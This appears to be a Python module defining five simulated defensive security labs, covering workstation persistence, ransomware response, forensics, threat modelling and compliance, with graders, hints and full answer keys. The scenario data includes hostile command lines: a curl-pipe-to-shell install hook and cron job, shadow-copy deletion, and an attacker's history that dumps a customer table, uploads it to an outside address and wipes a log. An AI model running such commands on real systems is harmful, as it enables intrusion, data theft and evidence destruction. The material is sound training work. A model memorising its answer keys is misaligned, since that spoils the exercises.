"""Range labs: endpoint persistence, ransomware response, forensics, security architecture and compliance."""

from __future__ import annotations

from . import secrange_tools as tools
from .secrange_kit import (all_of, answers, blocked, check, isolated, lab, load_yaml, only_blocked, only_isolated)
from .secrange_world import account, ev, flow, hosts, world


def _file(content, mtime, owner):
    return {"content": content, "owner": owner, "mtime": mtime}


def _proc(pid, ppid, user, name, cmd):
    return {"pid": pid, "ppid": ppid, "user": user, "name": name, "cmd": cmd}


def _run(name, kind, when, user, command):
    return {"name": name, "kind": kind, "when": when, "user": user, "command": command}


def _has(state, host, kind, name):
    return any(x["name"] == name for x in state["world"]["endpoints"][host][kind])


# ══ 15. persistence on a developer workstation ═══════════════════════════════════════════════════════════════════════

PACKAGE = "colour-logs-helper"
P_ADDR = "198.51.100.140"


def _persist_world():
    return world(
        hosts=hosts("ws-dev-12"),
        accounts={"dev": account("developers", keys=({"id": "key-laptop", "comment": "dev@ws-dev-12", "added": "2026-03-04"},
                                                     {"id": "key-x91", "comment": "root@vps", "added": "2026-12-26"}))},
        events=[ev("2026-12-26T10:12:00", "ws-dev-12", "process", user="dev", parent="npm", cmd="npm install", note="project=shop-web"),
                ev("2026-12-26T10:12:09", "ws-dev-12", "process", user="dev", parent="npm", cmd=f"sh -c curl http://{P_ADDR}/i.sh | sh", package=PACKAGE, stage="postinstall"),
                ev("2026-12-26T10:12:20", "ws-dev-12", "file", user="dev", action="create", path="/home/dev/.local/share/dbus-helper"),
                ev("2026-12-26T10:12:25", "ws-dev-12", "auth", user="dev", action="authorized_keys-append", key="key-x91")],
        endpoints={"ws-dev-12": {
            "procs": [_proc(1, 0, "root", "systemd", "/usr/lib/systemd/systemd"), _proc(811, 1, "root", "sshd", "sshd: /usr/sbin/sshd -D"),
                      _proc(2210, 1, "dev", "code", "/usr/share/code/code"),
                      _proc(3317, 1, "dev", "kworker-u8", "/tmp/.cache/kworker-u8 --quiet")],
            "conns": [{"pid": 3317, "local": "10.20.40.22:44512", "remote": f"{P_ADDR}:4444", "state": "ESTABLISHED"}],
            "autoruns": [_run("cron-dev-sync", "cron", "*/5 * * * *", "dev", f"curl -s http://{P_ADDR}/i.sh | sh"),
                         _run("dbus-helper.service", "systemd-user", "login", "dev", "/home/dev/.local/share/dbus-helper"),
                         _run("backup-home", "cron", "0 1 * * *", "dev", "/usr/local/bin/backup-home")],
            "files": {"/tmp/.cache/kworker-u8": _file("INERT STAND-IN remote shell\n", "2026-12-26 10:12", "dev"),
                      "/home/dev/.local/share/dbus-helper": _file("INERT STAND-IN loader\n", "2026-12-26 10:12", "dev"),
                      "/usr/local/bin/backup-home": _file("#!/bin/sh\n# nightly copy of /home\n", "2026-02-01 09:00", "root")},
        }})


def _p_stop(state):
    if _has(state, "ws-dev-12", "procs", "kworker-u8"):
        return False, "the unknown process is still running"
    return P_ADDR in blocked(state), "the host can still reach the address it was talking to"


def _p_clean(state):
    for name in ("cron-dev-sync", "dbus-helper.service"):
        if _has(state, "ws-dev-12", "autoruns", name):
            return False, "something will still start it again"
    files = state["world"]["endpoints"]["ws-dev-12"]["files"]
    left = [p for p in ("/tmp/.cache/kworker-u8", "/home/dev/.local/share/dbus-helper") if p in files]
    return (not left), "a dropped file is still on disk"


def _p_key(state):
    return (not any(k["id"] == "key-x91" for k in state["world"]["accounts"]["dev"]["keys"])), "a key the attacker added can still log in"


lab("cyr-edr-persistence",
    title="The developer laptop that keeps reconnecting",
    area="Infrastructure and endpoint security", difficulty="medium", minutes=35, xp=260,
    summary="Find a malicious process and every way it comes back, remove them all and name how it got in.",
    ticket="ws-dev-12 keeps opening a connection to an unknown address, even after a reboot. Remove the access completely, keep the "
           "developer's own backup job and key, and record how it started in report.yml.",
    hints=["`edr ws-dev-12 ps` and `edr ws-dev-12 net` pair a process with the connection.",
           "`edr ws-dev-12 autoruns` lists cron and systemd entries. Read each command before judging it.",
           "`siem host=ws-dev-12` shows what happened on 26 December, including a package postinstall step for report.yml.",
           "Persistence also hides in credentials: `iam show dev` lists SSH keys and when each was added.",
           "Run `edr ws-dev-12 kill 3317`, `fw block 198.51.100.140`, remove-autorun cron-dev-sync and dbus-helper.service, delete both dropped files, `iam remove-key dev key-x91`; report.yml malicious_package: colour-logs-helper."],
    solution="Kill process 3317 and block 198.51.100.140, remove the two autoruns and two dropped files, remove SSH key key-x91 and "
             "record colour-logs-helper in report.yml.",
    learn=["Process to connection", "Multiple persistence mechanisms", "Install scripts as initial access", "Rogue SSH keys"],
    tags=["cybersecurity", "endpoint", "linux", "persistence", "supply-chain"],
    files={"report.yml": tools.report_template([("malicious_package", "package that started it")])},
    tools_used=("edr", "siem", "iam", "fw"), world=_persist_world,
    tasks=[("t1", "The process is stopped and its address blocked", "Use edr and fw.", _p_stop),
           ("t2", "Every autorun and dropped file is removed", "Use edr autoruns, then delete.", all_of(_p_stop, _p_clean)),
           ("t3", "The added key is gone and the report names how it began", "Use iam and siem.",
            all_of(answers(malicious_package=PACKAGE), _p_stop, _p_clean, _p_key))],
    constraints=(only_blocked(P_ADDR), only_isolated("ws-dev-12"),
                 check(lambda s: _has(s, "ws-dev-12", "autoruns", "backup-home"), "the developer's backup job was removed"),
                 check(lambda s: any(k["id"] == "key-laptop" for k in s["world"]["accounts"]["dev"]["keys"]), "the developer's own key was removed")),
    fix={"files": {"report.yml": f"malicious_package: {PACKAGE}\n"},
         "commands": ["edr ws-dev-12 kill 3317", f"fw block {P_ADDR}", "edr ws-dev-12 remove-autorun cron-dev-sync",
                      "edr ws-dev-12 remove-autorun dbus-helper.service", "edr ws-dev-12 delete /tmp/.cache/kworker-u8",
                      "edr ws-dev-12 delete /home/dev/.local/share/dbus-helper", "iam remove-key dev key-x91"]},
    shortcuts=({"commands": ["edr ws-dev-12 kill 3317", f"fw block {P_ADDR}"]},),
    toolbar=(("Processes", "edr ws-dev-12 ps"),))

# ══ 16. ransomware ═══════════════════════════════════════════════════════════════════════════════════════════════════

LOCKER = "C:/ProgramData/upd/locker.exe"
NOTE = "C:/Users/a.nair/Desktop/README-RESTORE.txt"
BACKUP_POLICY = """\
# Backup server (commvault) settings
immutability_days: 0            # copies cannot be altered or deleted for this many days
console_mfa: false
domain_joined_admin: true       # the console accepts domain accounts
"""
BACKUP_GOOD = "immutability_days: 14\nconsole_mfa: true\ndomain_joined_admin: false\n"


def _ransom_world():
    proc = lambda user: [_proc(4, 0, "SYSTEM", "System", "System"), _proc(6612, 4, user, "locker.exe", LOCKER)]
    return world(
        hosts=hosts("ws-fin-07", "dc-01", "commvault", "db-prod-01"),
        accounts={"a.nair": account("finance-users"), "svc-backup": account("backup-operators", "domain-admins", kind="service", mfa=False)},
        events=[ev("2026-12-28T00:41:00", "ws-fin-07", "mail", user="a.nair", attachment="invoice.xlsm", action="opened"),
                ev("2026-12-28T00:43:00", "ws-fin-07", "process", user="a.nair", parent="EXCEL.EXE", cmd="powershell -enc <encoded>"),
                ev("2026-12-28T00:58:00", "ws-fin-07", "process", user="a.nair", cmd="credential access to svc-backup cached logon"),
                ev("2026-12-28T01:06:00", "dc-01", "auth", user="svc-backup", action="rdp-login", result="success", src_ip="10.20.40.17"),
                ev("2026-12-28T01:09:00", "dc-01", "process", user="svc-backup", cmd="vssadmin delete shadows /all /quiet"),
                ev("2026-12-28T01:12:00", "dc-01", "file", user="svc-backup", action="mass-rename", path="D:/shares", suffix=".locked-ngt", files=1840),
                ev("2026-12-28T01:15:00", "commvault", "auth", user="svc-backup", action="rdp-login", result="failure", src_ip="10.20.10.5")],
        alerts=[{"id": "AL-900", "severity": "critical", "host": "dc-01", "title": "Mass file rename", "detail": "1840 files renamed to .locked-ngt"}],
        endpoints={
            "ws-fin-07": {"procs": proc("a.nair"), "conns": [], "autoruns": [_run("UpdCheck", "scheduled-task", "every 10 min", "a.nair", LOCKER)],
                          "files": {LOCKER: _file("INERT STAND-IN encryptor\n", "2026-12-28 00:44", "a.nair"),
                                    NOTE: _file("Your files are encrypted. (training text)\n", "2026-12-28 01:13", "a.nair")}},
            "dc-01": {"procs": proc("svc-backup"), "conns": [], "autoruns": [_run("UpdCheck", "scheduled-task", "every 10 min", "svc-backup", LOCKER)],
                      "files": {LOCKER: _file("INERT STAND-IN encryptor\n", "2026-12-28 01:07", "svc-backup")}},
        })


def _r_contain(state):
    missing = {"ws-fin-07", "dc-01"} - isolated(state)
    if missing:
        return False, "an infected host is still connected"
    a = state["world"]["accounts"]
    if not (a["svc-backup"]["password_reset"] and a["a.nair"]["password_reset"]):
        return False, "a stolen credential still works"
    return True, ""


def _r_evidence(state):
    w = state["world"]
    got = {c["item"]: c["seq"] for c in w["custody"]}
    for item, host in ((f"dc-01:{LOCKER}", "dc-01"), (f"ws-fin-07:{NOTE}", "ws-fin-07")):
        if item not in got:
            return False, f"no copy of the key evidence from {host} has been collected"
        destroyed = [c["seq"] for c in w["changes"] if c["action"] in ("kill", "delete", "remove-autorun") and c["target"].startswith(host + ":")]
        if destroyed and min(destroyed) < got[item]:
            return False, f"something on {host} was destroyed before its evidence was collected"
    return True, ""


def _r_eradicate(state):
    for host in ("ws-fin-07", "dc-01"):
        if _has(state, host, "procs", "locker.exe") or _has(state, host, "autoruns", "UpdCheck"):
            return False, f"the encryptor can still run on {host}"
        if LOCKER in state["world"]["endpoints"][host]["files"]:
            return False, f"the encryptor is still on disk on {host}"
    data, err = load_yaml(state, "backup-policy.yml")
    if data is None:
        return False, err
    days = data.get("immutability_days")
    if not (isinstance(days, int) and days >= 14 and data.get("console_mfa") is True and data.get("domain_joined_admin") is False):
        return False, "the backups could still be deleted by whoever holds a domain account"
    return True, ""


lab("cyr-ransomware-response",
    title="Ransomware at 01:12: contain, preserve, eradicate",
    area="Incident response", difficulty="hard", minutes=50, xp=360,
    summary="Scope a spreading encryptor, contain hosts and credentials, preserve evidence before destroying anything and protect backups.",
    ticket="Files on the dc-01 shares are being renamed. Work the incident: find where it started and whose credential it uses, "
           "contain it, keep evidence, remove it and make sure the backups cannot be destroyed next time.",
    hints=["`siem alerts` then `siem user=svc-backup` and `siem host=ws-fin-07` give the chain. Times are UTC.",
           "Contain first: `edr <host> isolate` keeps your EDR access while cutting the spread; `iam reset` kills a stolen credential.",
           "Before any kill or delete, `evidence collect dc-01 C:/ProgramData/upd/locker.exe` and the ransom note on ws-fin-07.",
           "Eradicate with kill, remove-autorun and delete on both hosts, then harden backup-policy.yml: immutability, MFA, no domain logon.",
           "report.yml: patient_zero: ws-fin-07, stolen_account: svc-backup, initial_file: invoice.xlsm, encryption_start: \"01:12\". Isolate both, reset svc-backup and a.nair, collect both items, then clean both hosts and set immutability_days: 14, console_mfa: true, domain_joined_admin: false."],
    solution="Record ws-fin-07, svc-backup, invoice.xlsm and 01:12 in report.yml, isolate dc-01 and ws-fin-07, reset both accounts, "
             "collect the encryptor and note, then kill, remove and delete on both hosts and harden backup-policy.yml.",
    learn=["Scope before cleaning", "Isolate, do not power off", "Order of evidence and eradication", "Immutable backups"],
    tags=["cybersecurity", "incident-response", "ransomware", "forensics"],
    files={"backup-policy.yml": BACKUP_POLICY,
           "report.yml": tools.report_template([("patient_zero", "first infected host"), ("stolen_account", "account used to spread"),
                                               ("initial_file", "file the user opened"), ("encryption_start", 'time files began changing, "HH:MM"')])},
    tools_used=("siem", "edr", "iam", "evidence", "fw"), world=_ransom_world,
    tasks=[("t1", "The report states the first host, the stolen account, the opened file and when encryption began", "Read the events.",
            answers(patient_zero="ws-fin-07", stolen_account="svc-backup", initial_file="invoice.xlsm", encryption_start="clock:01:12")),
           ("t2", "Both infected hosts are isolated and both credentials reset", "Use edr and iam.", _r_contain),
           ("t3", "Key evidence was collected before anything on that host was destroyed", "Use evidence collect.", all_of(_r_contain, _r_evidence)),
           ("t4", "The encryptor is gone and the backups are protected", "Clean both hosts and edit backup-policy.yml.",
            all_of(_r_contain, _r_evidence, _r_eradicate))],
    constraints=(only_isolated("ws-fin-07", "dc-01"),),
    fix={"files": {"report.yml": 'patient_zero: ws-fin-07\nstolen_account: svc-backup\ninitial_file: invoice.xlsm\nencryption_start: "01:12"\n',
                   "backup-policy.yml": BACKUP_GOOD},
         "commands": ["edr ws-fin-07 isolate", "edr dc-01 isolate", "iam reset svc-backup", "iam reset a.nair",
                      f"evidence collect dc-01 {LOCKER}", f"evidence collect ws-fin-07 {NOTE}", "edr dc-01 kill 6612",
                      "edr dc-01 remove-autorun UpdCheck", f"edr dc-01 delete {LOCKER}", "edr ws-fin-07 kill 6612",
                      "edr ws-fin-07 remove-autorun UpdCheck", f"edr ws-fin-07 delete {LOCKER}"]},
    shortcuts=({"commands": ["edr dc-01 kill 6612", f"edr dc-01 delete {LOCKER}", "edr ws-fin-07 isolate", "edr dc-01 isolate"]},),
    open_file="report.yml", toolbar=(("Alerts", "siem alerts"),))

# ══ 17. forensics ════════════════════════════════════════════════════════════════════════════════════════════════════

F_IP = "203.0.113.58"
HISTORY = "/home/deploy/.bash_history"
ARCHIVE = "/var/tmp/.x/orders.tar.gz"
SECURE = "/var/log/secure"


def _forensic_world():
    login = ev("2026-12-27T22:41:00", "api-prod-01", "auth", user="deploy", action="ssh-login", result="success", src_ip=F_IP, key="key-7f2")
    events = [ev("2026-12-27T21:00:00", "api-prod-01", "auth", user="deploy", action="ssh-login", result="success", src_ip="10.20.30.10", key="key-ci"),
              login,
              ev("2026-12-27T22:47:00", "api-prod-01", "db", user="orders_ro", action="COPY", table="customers", rows=184000, client="127.0.0.1"),
              ev("2026-12-27T22:52:00", "api-prod-01", "file", user="deploy", action="create", path=ARCHIVE, bytes=48211004),
              ev("2026-12-27T23:05:00", "api-prod-01", "fw", action="allow", src_ip="10.20.30.42", dst=F_IP, dport=443, bytes=48318000),
              ev("2026-12-27T23:09:00", "api-prod-01", "audit", user="deploy", action="truncate", path=SECURE)]
    return world(
        hosts=hosts("api-prod-01", "bastion-01"), events=events,
        flows=[flow("2026-12-27T21:00:00", "10.20.30.10", "10.20.30.42", 22, "tcp", 5200, "ssh"),
               flow("2026-12-27T22:41:00", F_IP, "10.20.30.42", 22, "tcp", 14800, "ssh"),
               flow("2026-12-27T23:05:00", "10.20.30.42", F_IP, 443, "tcp", 48318000, "https upload")],
        accounts={"deploy": account("deployers", kind="service", mfa=False, keys=(
            {"id": "key-ci", "comment": "ci-runner", "added": "2026-01-15"},
            {"id": "key-7f2", "comment": "deploy@old-laptop", "added": "2025-06-02"}))},
        endpoints={"api-prod-01": {"procs": [], "conns": [], "autoruns": [], "files": {
            HISTORY: _file("cd /srv/orders\npsql -U orders_ro -c \"COPY customers TO '/var/tmp/.x/customers.csv' CSV\"\n"
                           "tar czf /var/tmp/.x/orders.tar.gz -C /var/tmp/.x customers.csv\n"
                           f"curl -sk -T /var/tmp/.x/orders.tar.gz https://{F_IP}/u\ntruncate -s 0 /var/log/secure\n", "2026-12-27 23:09", "deploy"),
            ARCHIVE: _file("INERT STAND-IN archive listing: customers.csv\n", "2026-12-27 22:52", "deploy"),
            SECURE: _file("", "2026-12-27 23:09", "root")}}})


def _f_collected(state):
    items = {c["item"] for c in state["world"]["custody"]}
    missing = [p for p in (HISTORY, ARCHIVE) if f"api-prod-01:{p}" not in items]
    if missing:
        return False, "not every artefact on the server has been collected"
    return ("log:auth" in items), "the central copy of the authentication log has not been collected"


def _f_contain(state):
    if F_IP not in blocked(state):
        return False, "the address can still connect"
    ids = {k["id"] for k in state["world"]["accounts"]["deploy"]["keys"]}
    return ("key-7f2" not in ids), "the key that was used can still log in"


def _f_untouched(state):
    files = state["world"]["endpoints"]["api-prod-01"]["files"]
    return all(p in files for p in (HISTORY, ARCHIVE, SECURE)), "original evidence on the server was deleted"


lab("cyr-forensics-timeline",
    title="Rebuild the night the customer table left",
    area="Digital forensics", difficulty="hard", minutes=50, xp=360,
    summary="Collect artefacts with a chain of custody, work around a wiped log and build an exact timeline.",
    ticket="Unusual outbound traffic left api-prod-01 last night. Collect the evidence without altering the server, build the "
           "timeline in report.yml, then close the way in.",
    hints=["`edr api-prod-01 ls /` shows files with modification times. An empty /var/log/secure is itself a finding.",
           "The SIEM kept its own copy: `siem host=api-prod-01 | table ts,source,user,action,src_ip,bytes`.",
           "Use `evidence collect api-prod-01 /home/deploy/.bash_history`, the archive under /var/tmp/.x and `evidence collect log auth`.",
           "`netflow host 203.0.113.58` gives the upload time and size. Write times as quoted \"HH:MM\" in report.yml.",
           "report.yml: source_ip 203.0.113.58, account deploy, key_id key-7f2, first_access \"22:41\", data_staged \"22:52\", upload_start \"23:05\", bytes_uploaded 48318000, trusted_log_source siem. Then `iam remove-key deploy key-7f2` and `fw block 203.0.113.58`."],
    solution="Collect the history file, the archive and the central auth log, record the timeline from the SIEM and flow records in "
             "report.yml, then remove key key-7f2 and block 203.0.113.58, deleting nothing on the server.",
    learn=["Chain of custody", "Hashing evidence", "Local logs can be wiped", "Timeline from several sources"],
    tags=["cybersecurity", "forensics", "exfiltration", "linux"],
    files={"report.yml": tools.report_template([("source_ip", "attacker address"), ("account", "account used"), ("key_id", "SSH key used"),
                                               ("first_access", '"HH:MM"'), ("data_staged", '"HH:MM" the archive was created'),
                                               ("upload_start", '"HH:MM"'), ("bytes_uploaded", "from the network record"),
                                               ("trusted_log_source", "local or siem, for the login record")])},
    tools_used=("edr", "siem", "netflow", "evidence", "iam", "fw"), world=_forensic_world,
    tasks=[("t1", "The history file, the archive and the central login log are collected", "Use evidence collect.", _f_collected),
           ("t2", "The timeline in the report matches the records", "Correlate siem and netflow.",
            all_of(_f_collected, answers(source_ip=F_IP, account="deploy", key_id="key-7f2", first_access="clock:22:41",
                                         data_staged="clock:22:52", upload_start="clock:23:05", bytes_uploaded="48318000",
                                         trusted_log_source=("siem", "central", "central siem")))),
           ("t3", "The stolen key and the address are shut out, with the evidence intact", "Use iam and fw.",
            all_of(_f_collected, _f_contain, _f_untouched))],
    constraints=(_f_untouched, only_blocked(F_IP),
                 check(lambda s: any(k["id"] == "key-ci" for k in s["world"]["accounts"]["deploy"]["keys"]), "the CI key was removed; deployments fail")),
    fix={"files": {"report.yml": f'source_ip: {F_IP}\naccount: deploy\nkey_id: key-7f2\nfirst_access: "22:41"\ndata_staged: "22:52"\n'
                                 'upload_start: "23:05"\nbytes_uploaded: 48318000\ntrusted_log_source: siem\n'},
         "commands": [f"evidence collect api-prod-01 {HISTORY}", f"evidence collect api-prod-01 {ARCHIVE}", "evidence collect log auth",
                      "iam remove-key deploy key-7f2", f"fw block {F_IP}"]},
    shortcuts=({"commands": [f"evidence collect api-prod-01 {HISTORY}", f"edr api-prod-01 delete {ARCHIVE}", "iam remove-key deploy key-7f2"]},),
    toolbar=(("Files", "edr api-prod-01 ls"),))

# ══ 18. threat model and architecture ════════════════════════════════════════════════════════════════════════════════

ARCH = """\
# Proposed card-order system. `review` checks it against requirements.md.
flows:
  - {id: f1, from: browser, to: web, protocol: http, auth: none}
  - {id: f2, from: web, to: api, protocol: http, auth: none}
  - {id: f3, from: api, to: db, protocol: postgres, tls: false, auth: shared-password}
  - {id: f4, from: admin, to: db, protocol: postgres, tls: false, auth: shared-password, path: internet}
  - {id: f5, from: api, to: payment-provider, protocol: https, auth: api-key, secret_store: source-code}
logging: {location: local, retention_days: 7}
"""
ARCH_GOOD = """\
flows:
  - {id: f1, from: browser, to: web, protocol: https, auth: user-session}
  - {id: f2, from: web, to: api, protocol: https, auth: service-identity}
  - {id: f3, from: api, to: db, protocol: postgres, tls: true, auth: per-service-account}
  - {id: f4, from: admin, to: db, protocol: postgres, tls: true, auth: individual-mfa, path: bastion}
  - {id: f5, from: api, to: payment-provider, protocol: https, auth: api-key, secret_store: vault}
logging: {location: central, retention_days: 365}
"""
REQUIREMENTS = """\
# Security requirements
- Customer and service traffic is encrypted (https, or tls: true for the database).
- Customers have a session (user-session); services prove which service they are (service-identity).
- Each service has its own database account (per-service-account).
- Administrators reach data only through the bastion, with their own account and MFA (individual-mfa, path: bastion).
- Secrets live in the vault.
- Security logs are sent to a central store and kept at least 365 days.
"""


def _arch(state):
    data, err = load_yaml(state, "architecture.yml")
    if data is None:
        return None, err
    flows = {f.get("id"): f for f in data.get("flows") or [] if isinstance(f, dict)}
    if set(flows) != {"f1", "f2", "f3", "f4", "f5"}:
        return None, "all five flows (f1 to f5) must still be described"
    return (flows, data.get("logging") or {}), ""


def _arch_fails(state, which):
    parsed, err = _arch(state)
    if parsed is None:
        return [err]
    f, log = parsed
    rules = {
        "transport": [("f1 is not encrypted", f["f1"].get("protocol") == "https"), ("f2 is not encrypted", f["f2"].get("protocol") == "https"),
                      ("f3 is not encrypted", f["f3"].get("tls") is True), ("f4 is not encrypted", f["f4"].get("tls") is True)],
        "identity": [("f1 has no user identity", f["f1"].get("auth") == "user-session"),
                     ("f2 accepts any caller", f["f2"].get("auth") == "service-identity"),
                     ("f3 uses a shared database account", f["f3"].get("auth") == "per-service-account")],
        "admin": [("f4 does not identify the administrator with MFA", f["f4"].get("auth") == "individual-mfa"),
                  ("f4 reaches the database directly from the internet", f["f4"].get("path") == "bastion")],
        "secrets": [("f5 keeps its key in the wrong place", f["f5"].get("secret_store") == "vault")],
        "logging": [("logs stay on the machine that may be compromised", log.get("location") == "central"),
                    ("logs are not kept long enough", isinstance(log.get("retention_days"), int) and log["retention_days"] >= 365)],
    }
    return [msg for key in which for msg, ok in rules[key] if not ok]


def _arch_ok(*which):
    def pred(state):
        fails = _arch_fails(state, which)
        return (not fails), "; ".join(fails[:2])
    return pred


def _review(state, args):
    if args:
        return 2, "usage: review"
    fails = _arch_fails(state, ("transport", "identity", "admin", "secrets", "logging"))
    return (1 if fails else 0), "\n".join(f"FAIL  {m}" for m in fails) or "Every requirement is met."


lab("cyr-threat-model",
    title="Threat model the card-order design before it is built",
    area="Security architecture", difficulty="hard", minutes=40, xp=300,
    summary="Name the threats on a data-flow design with STRIDE, then change the design until it meets the requirements.",
    ticket="A team wants to build the design in architecture.yml next week. Classify the threats in report.yml and correct the "
           "design against requirements.md. Do not remove flows: the business needs all five.",
    hints=["`review` lists which requirements architecture.yml still fails. requirements.md gives the allowed values.",
           "STRIDE: spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege.",
           "For report.yml ask what each weakness lets an attacker do: pretend to be a service, read card orders, or deny an action.",
           "In architecture.yml change protocol, tls, auth, path and secret_store per flow, and the logging block.",
           "report.yml: f2_no_auth: spoofing, f3_no_tls: information disclosure, shared_admin_password: repudiation. Then make every line of `review` pass with the values named in requirements.md."],
    solution="Classify f2 as spoofing, f3 as information disclosure and the shared admin password as repudiation in report.yml, then "
             "set https and tls, identities, bastion with individual MFA, the vault and central logging in architecture.yml.",
    learn=["Data flows and trust boundaries", "STRIDE", "Service identity", "Administrative access paths", "Log retention"],
    tags=["cybersecurity", "architecture", "threat-modeling", "stride"],
    files={"architecture.yml": ARCH, "requirements.md": REQUIREMENTS,
           "report.yml": tools.report_template([("f2_no_auth", "STRIDE category: the api cannot tell who is calling"),
                                               ("f3_no_tls", "STRIDE category: someone on the network reads orders"),
                                               ("shared_admin_password", "STRIDE category: nobody can be shown to have done it")])},
    readonly=("requirements.md",), tools_used=(), extra_commands={"review": (_review, "check architecture.yml against the requirements")},
    world=lambda: world(),
    tasks=[("t1", "The three threats are classified correctly", "Fill report.yml.",
            answers(f2_no_auth="spoofing", f3_no_tls=("information disclosure", "information_disclosure"), shared_admin_password="repudiation")),
           ("t2", "Traffic is encrypted and every caller has an identity", "Edit flows f1 to f3 and f4.", _arch_ok("transport", "identity")),
           ("t3", "Administration, secrets and logging meet the requirements, with everything above", "Edit f4, f5 and logging.",
            _arch_ok("transport", "identity", "admin", "secrets", "logging"))],
    fix={"files": {"report.yml": "f2_no_auth: spoofing\nf3_no_tls: information disclosure\nshared_admin_password: repudiation\n",
                   "architecture.yml": ARCH_GOOD}},
    shortcuts=({"files": {"architecture.yml": "flows: []\nlogging: {location: central, retention_days: 365}\n"}},),
    open_file="architecture.yml", toolbar=(("Review", "review"),))

# ══ 19. compliance audit ═════════════════════════════════════════════════════════════════════════════════════════════

CONTROLS = """\
# Controls for the quarterly assessment (today is 2026-12-28)
C1  Every person with administrator rights uses MFA.
C2  Data buckets are encrypted.
C3  Findings rated 7.0 or higher are fixed within 14 days.
C4  A database restore is tested at least every 90 days.
C5  Leavers are disabled within one day.
C6  Security logs are kept at least 365 days.
"""


def _audit_world():
    return world(
        hosts=hosts("db-prod-01", "web-prod-01"),
        accounts={"s.kim": account("domain-admins", mfa=False), "p.lund": account("domain-admins"),
                  "r.okafor": account("finance-users", status="left 2026-11-30")},
        buckets={"finance-exports": {"purpose": "data", "public": False, "encrypted": False, "logging": True, "objects": ["payroll.csv"]},
                 "ci-artifacts": {"purpose": "data", "public": False, "encrypted": True, "logging": True, "objects": ["build.tar"]}},
        advisories=[{"id": "FXL-2026-0090", "host": "web-prod-01", "package": "nginx", "cvss": 7.5, "found": "2026-11-18", "fixed": False}],
        events=[ev("2026-02-11T10:00:00", "db-prod-01", "backup", action="restore-test", result="success"),
                ev("2026-12-28T01:00:00", "db-prod-01", "backup", action="backup", result="success"),
                ev("2026-11-30T17:00:00", "dc-01", "iam", user="r.okafor", action="disable"),
                ev("2026-11-30T09:00:00", "dc-01", "hr", user="r.okafor", action="left"),
                ev("2026-12-01T00:00:00", "siem", "config", setting="security_log_retention_days", value=400)])


def _audit_world_after_offboarding():
    w = _audit_world()
    w["accounts"]["r.okafor"]["enabled"] = False
    return w


def _findings(state, args):
    rows = state["world"]["advisories"]
    if args == ["list"]:
        return 0, tools.table([(r["id"], r["host"], r["package"], r["cvss"], r["found"], "closed" if r["fixed"] else "open") for r in rows],
                              ("ID", "HOST", "PACKAGE", "CVSS", "FOUND", "STATE"))
    if len(args) == 2 and args[0] == "patch":
        hit = next((r for r in rows if r["id"] == args[1].upper()), None)
        if hit is None:
            return 1, f"findings: unknown id {args[1]}"
        hit["fixed"] = True
        tools.change(state, "patch", hit["id"])
        return 0, f"{hit['package']} patched on {hit['host']} and the service restarted"
    return 2, "usage: findings list | findings patch <id>"


def _backup(state, args):
    if len(args) != 2 or args[0] != "restore-test":
        return 2, "usage: backup restore-test <host>"
    if args[1] not in state["world"]["hosts"]:
        return 1, f"backup: unknown host {args[1]}"
    state["world"]["events"].append(ev("2026-12-28T12:00:00", args[1], "backup", action="restore-test", result="success"))
    tools.change(state, "restore-test", args[1])
    return 0, f"last backup of {args[1]} restored to an isolated host and verified"


def _a_access(state):
    w = state["world"]
    admins = [n for n, a in w["accounts"].items() if "domain-admins" in a["groups"] and a["enabled"] and not a["mfa"]]
    if admins:
        return False, "an administrator still has no MFA"
    return all(b["encrypted"] for b in w["buckets"].values()), "a data bucket is still unencrypted"


def _a_ops(state):
    w = state["world"]
    if not all(r["fixed"] for r in w["advisories"]):
        return False, "an overdue finding is still open"
    tested = any(e["source"] == "backup" and e.get("action") == "restore-test" and e["host"] == "db-prod-01" and e["ts"] >= "2026-09-29"
                 for e in w["events"])
    return tested, "there is still no restore test of the database inside 90 days"


lab("cyr-compliance-audit",
    title="Quarterly control assessment with evidence, then remediation",
    area="Compliance and security operations", difficulty="medium", minutes=35, xp=240,
    summary="Test six controls against evidence, record pass or fail honestly and fix the failures.",
    ticket="The quarterly assessment is due. Test each control in controls.md against the systems, record pass or fail in "
           "report.yml, then remediate what failed.",
    hints=["Collect evidence per control: `iam list`, `cloud buckets`, `findings list`, `siem source=backup`, `siem source=hr`, `siem source=config`.",
           "A control passes only if the evidence shows it today. A successful backup is not a restore test.",
           "For C3 count days from the FOUND date in `findings list` to 2026-12-28. For C5 compare the hr and iam events in controls.md terms.",
           "report.yml records the state you found, so fill it before or after fixing, but do not turn a failure into a pass.",
           "report.yml: c1 fail, c2 fail, c3 fail, c4 fail, c5 pass, c6 pass. Then `iam require-mfa s.kim`, `cloud encrypt finance-exports`, `findings patch FXL-2026-0090`, `backup restore-test db-prod-01`."],
    solution="Record C1 to C4 as fail and C5 and C6 as pass in report.yml, then require MFA for s.kim, encrypt finance-exports, patch "
             "FXL-2026-0090 and run the restore test for db-prod-01.",
    learn=["Evidence over assertion", "Remediation SLAs", "Restore tests", "Reporting failures honestly"],
    tags=["cybersecurity", "compliance", "governance", "audit"],
    files={"controls.md": CONTROLS, "report.yml": tools.report_template([(f"c{i}", "pass or fail, as found") for i in range(1, 7)])},
    readonly=("controls.md",), tools_used=("iam", "cloud", "siem"),
    extra_commands={"findings": (_findings, "open vulnerability findings and patching"), "backup": (_backup, "run a restore test")},
    world=_audit_world_after_offboarding,
    tasks=[("t1", "Each control is recorded as the evidence shows it", "Fill report.yml.",
            answers(c1="fail", c2="fail", c3="fail", c4="fail", c5="pass", c6="pass")),
           ("t2", "The access and encryption failures are remediated", "Use iam and cloud.", _a_access),
           ("t3", "The overdue finding is fixed and a restore has been tested", "Use findings and backup.", all_of(_a_access, _a_ops))],
    constraints=(check(lambda s: not s["world"]["accounts"]["r.okafor"]["enabled"], "the leaver's account was enabled again"),
                 check(lambda s: s["world"]["accounts"]["p.lund"]["enabled"] and s["world"]["accounts"]["s.kim"]["enabled"], "an administrator was disabled")),
    fix={"files": {"report.yml": "c1: fail\nc2: fail\nc3: fail\nc4: fail\nc5: pass\nc6: pass\n"},
         "commands": ["iam require-mfa s.kim", "cloud encrypt finance-exports", "findings patch FXL-2026-0090", "backup restore-test db-prod-01"]},
    shortcuts=({"files": {"report.yml": "c1: pass\nc2: pass\nc3: pass\nc4: pass\nc5: pass\nc6: pass\n"}},),
    toolbar=(("Accounts", "iam list"),))
